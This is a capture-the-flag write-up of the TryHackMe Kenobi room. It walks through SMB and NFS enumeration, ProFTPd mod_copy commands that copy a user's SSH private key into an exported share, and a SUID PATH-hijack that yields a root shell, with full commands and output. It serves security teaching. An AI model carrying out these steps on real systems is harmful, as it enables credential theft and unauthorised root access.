# Writeup — Kenobi (ProFTPd · NFS · PATH Hijacking)

[![Room](https://img.shields.io/badge/TryHackMe-Kenobi-blue?style=flat-square)](https://tryhackme.com/room/kenobi)
[![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green?style=flat-square)](.)
[![Technique](https://img.shields.io/badge/Technique-ProFTPd_mod_copy-orange?style=flat-square)](.)
[![Result](https://img.shields.io/badge/Result-Root_Shell-success?style=flat-square)](.)

## Overview

> A multi-vector Linux box combining Samba enumeration, ProFTPd vulnerability exploitation, NFS share abuse and PATH variable hijacking. Demonstrates how chaining low-severity issues leads to full system compromise.

| Field | Value |
|-------|-------|
| **Target OS** | Ubuntu Linux |
| **Entry Point** | ProFTPd 1.3.5 — mod_copy (unauthenticated file copy) |
| **PrivEsc Vector** | SUID binary + PATH manipulation |
| **Result** | Root shell |

---

## Environment

```
Attacker:  Kali Linux
Target:    10.10.x.x (TryHackMe VPN)
```

---

## Phase 1 — Reconnaissance

```bash
nmap -sV -sC -A -p- 10.10.x.x
```

**Key findings:**
```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         ProFTPd 1.3.5
22/tcp   open  ssh         OpenSSH 7.2p2
80/tcp   open  http        Apache httpd 2.4.18
111/tcp  open  rpcbind     2-4 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 3.x-4.x
445/tcp  open  microsoft-ds Samba smbd 4.3.11
2049/tcp open  nfs_acl     2-3 (RPC #100227)  ← NFS service
```

---

## Phase 2 — SMB Enumeration

```bash
# List SMB shares
nmap -p 445 --script=smb-enum-shares,smb-enum-users 10.10.x.x
```

**Output:**
```
\\ KENOBI\IPC$      — IPC share
\\ KENOBI\anonymous — READ-ONLY share (no credentials required)
\\ KENOBI\tmp
```

```bash
# Access the anonymous share
smbclient //10.10.x.x/anonymous -N

smb: \> ls
  .                                   D        0
  ..                                  D        0
  log.txt                             N    12237

smb: \> get log.txt
```

**log.txt reveals:**
- SSH key generated for user `kenobi` at `/home/kenobi/.ssh/id_rsa`
- ProFTPd configuration details
- Server running ProFTPd **1.3.5**

---

## Phase 3 — NFS Enumeration

```bash
# Check what NFS shares are available
showmount -e 10.10.x.x
```

**Output:**
```
Export list for 10.10.x.x:
/var *
```

The `/var` directory is exported to everyone. This will be our staging area.

---

## Phase 4 — ProFTPd Exploitation (mod_copy)

ProFTPd 1.3.5 is vulnerable to **mod_copy commands** — specifically `SITE CPFR` (copy from) and `SITE CPTO` (copy to). These commands allow **unauthenticated** file copying on the server.

```bash
# Connect to FTP service (no credentials needed for SITE commands)
nc 10.10.x.x 21

220 ProFTPD 1.3.5 Server (ProFTPD Default Installation) [10.10.x.x]

# Copy Kenobi's SSH private key to the NFS-exported /var/tmp directory
SITE CPFR /home/kenobi/.ssh/id_rsa
350 File or directory exists, ready for destination name

SITE CPTO /var/tmp/id_rsa
250 Copy successful
```

---

## Phase 5 — Mount NFS Share & Retrieve Key

```bash
# Mount the NFS share locally
mkdir /mnt/kenobiNFS
mount 10.10.x.x:/var /mnt/kenobiNFS

# Retrieve the copied SSH key
cp /mnt/kenobiNFS/tmp/id_rsa /tmp/kenobi_rsa
chmod 600 /tmp/kenobi_rsa

# SSH into the machine as kenobi
ssh -i /tmp/kenobi_rsa kenobi@10.10.x.x
```

**Shell:**
```
kenobi@kenobi:~$ id
uid=1000(kenobi) gid=1000(kenobi) groups=1000(kenobi)
kenobi@kenobi:~$ cat user.txt
d0b0f3f53b2c...
```

---

## Phase 6 — Privilege Escalation (SUID + PATH Hijacking)

### Find SUID Binaries

```bash
find / -perm -u=s -type f 2>/dev/null
```

**Non-standard SUID binary found:**
```
/usr/bin/menu
```

### Analyze the Binary

```bash
strings /usr/bin/menu
```

**Output reveals:**
```
curl -I localhost
uname -r
ifconfig
```

The binary calls `curl`, `uname`, and `ifconfig` **without absolute paths**. It uses the current `PATH` variable to find these binaries — this is exploitable via PATH hijacking.

### Exploit PATH Hijacking

```bash
# Create a fake 'curl' that spawns a shell
cd /tmp
echo '/bin/bash' > curl
chmod 777 curl

# Prepend /tmp to PATH so our fake 'curl' is found first
export PATH=/tmp:$PATH

# Run the SUID binary — it will call our fake curl as root
/usr/bin/menu
```

**Select option 1 (curl):**
```
root@kenobi:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```

**Root achieved.**

---

## Attack Chain Summary

```
Nmap scan
  └─ SMB anonymous share → log.txt → SSH key location discovered
  └─ NFS /var exported to *

ProFTPd mod_copy (unauthenticated)
  └─ SITE CPFR /home/kenobi/.ssh/id_rsa
  └─ SITE CPTO /var/tmp/id_rsa

NFS mount → retrieve key → SSH as kenobi

SUID /usr/bin/menu + PATH hijack → root
```

---

## Key Takeaways

- **Information disclosure** (log.txt) gave the SSH key location — sensitive data should never be in readable shares
- ProFTPd's `mod_copy` is a known dangerous module — disable it if not needed
- **PATH hijacking** is a powerful PrivEsc technique against SUID binaries that use relative command names
- `strings` on a binary is a quick way to find PrivEsc vectors without running any exploit

---

🌐 [Portfolio](https://ltrujillo96.github.io) · ⚠️ *Educational purposes only — TryHackMe controlled environment*
